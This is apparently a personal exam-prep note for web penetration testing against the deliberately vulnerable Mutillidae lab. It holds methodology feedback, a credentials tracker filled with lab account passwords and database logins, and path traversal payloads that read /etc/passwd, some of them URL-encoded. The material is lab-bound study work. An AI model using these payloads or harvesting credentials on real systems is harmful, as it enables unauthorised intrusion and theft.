
**File and resource attacks**

- Block A, first part. Again, same: first block analyze candidates with curl. This is not accurate. Many false positives (file, load, template... You can find those everywhere and means nothing). Change this to manual inspection and recognition from BurpSuite. Except form very specific scenarios, this makes little sense. For example, for command injection: this is not taking that into account.
- Black A, second part. Same here, it's assuming, first, that you have source files in recon, which is not true; and second, that input type is file, which will be missing text types pointing to command injections, as an example.
- Block B. No, reduce. We don't wan't curl. It's way faster with BS.    
    - In case path traversal first attempt doesn't work, remember further techniques (like double encoding and url encoding) and check other differences (status and size)
- Block D. **Really interesting**: raw data exfiltration. Which would be the main files to inspect here?
- When finding source code files, how to download raw, source code instead of its execution?
- Check extension output when saving result from exiftool
- What's the best utility of commix? 
    - From all options (reverse or bind connection, os shell), what should I select? 
    - Is the key of commix executing commands through the shell directly on the victim's system?
- Check extensions on BurpSuite for the exam
- **Important**: Create flow diagram for the simplest overview possible
    - Main points and sub branching for each
    - Separate each main category so it gives the full, clarified overview. For example, at the top: Path traversal, Command injection, File upload. From each, items belonging to each category should unfold. And this would be recursive. Same for each item inside. And so on
    - It should be easily readable
    - Example
    ```
    Path traversal
        - Try ../../../etc/passwd
        - If not, try ..%2f..%2f..%2fetc%2fpasswd
        - If not, ...
    ```

***

## 🔑 CREDENTIALS TRACKER (all targets)

*Update live for any credential, hash, token or key.*

| Username | Password / hash / token | Source | Works on | Notes |
| :------- | :---------------------- | :----- | :------- | :---- |
| `None` | `DU837HHFYTEYUE9S1934` | `JS hidden file` | `http://meta2/mutillidae/javascript/html5-secrets.js` | `-` |
| `dbHost=localhost, dbUser=root, dbName=metasploit` | `' '` | `mutillidae/inc` | `http://meta2/mutillidae/inc` | `root` |
| `admin` | `adminpass, phrase=Monkey!!!` | `/passwords/accounts.txt` | `http://meta2/mutillidae/passwords/accounts.txt` | `user` 
| `adrian` | `somepassword, phrase=Zombie Films Rock!!!` | `/passwords/accounts.txt` | `http://meta2/mutillidae/passwords/accounts.txt` | `user` 
| `john` | `monkey, phrase=I like the smell of confunk` | `/passwords/accounts.txt` | `http://meta2/mutillidae/passwords/accounts.txt` | `user` 
| `ed` | `pentest, phrase=Commandline KungFu anyone?` | `/passwords/accounts.txt` | `http://meta2/mutillidae/passwords/accounts.txt` | `user` 
| `dbHost=localhost,dbUser=root,dbName=owasp10` | `root` | `mutillidae/config.inc` | `http://meta2/mutillidae/config.inc` | `admin` |
| `<user>` | `<secret>` | `<source>` | `<url or service>` | `<access level>` |

```
Username=admin
Password=adminpass
Signature=Monkey!

Username=adrian
Password=somepassword
Signature=Zombie Films Rock!

Username=john
Password=monkey
Signature=I like the smell of confunk

Username=jeremy
Password=password
Signature=d1373 1337 speak

Username=bryce
Password=password
Signature=I Love SANS

Username=samurai
Password=samurai
Signature=Carving Fools

Username=jim
Password=password
Signature=Jim Rome is Burning

Username=bobby
Password=password
Signature=Hank is my dad

Username=simba
Password=password
Signature=I am a cat

Username=dreveil
Password=password
Signature=Preparation H

Username=scotty
Password=password
Signature=Scotty Do

Username=cal
Password=password
Signature=Go Wildcats

Username=john
Password=password
Signature=Do the Duggie!

Username=kevin
Password=42
Signature=Doug Adams rocks

Username=dave
Password=set
Signature=Bet on S.E.T. FTW

Username=ed
Password=pentest
Signature=Commandline KungFu anyone?
```

***

## 📝 EXAM QUESTION SCRATCHPAD

- **`Qxx`:** `<what it asks>` → `<where the answer is or will be>`

***

## 💡 QUICK TIPS

1. Read all exam questions at the start. Group them by target and note the group in each target's overview.
2. Screenshot key request/response pairs (flags, version banners, successful exploits) from Burp Repeater.
3. Verify versions in HTTP responses or the application UI, not only in service scans.
4. Keep this file local and offline. Have tools and wordlists ready before you start.

***

To add a target, copy the `🛠 TARGET:` block and change the IP, role and related questions.
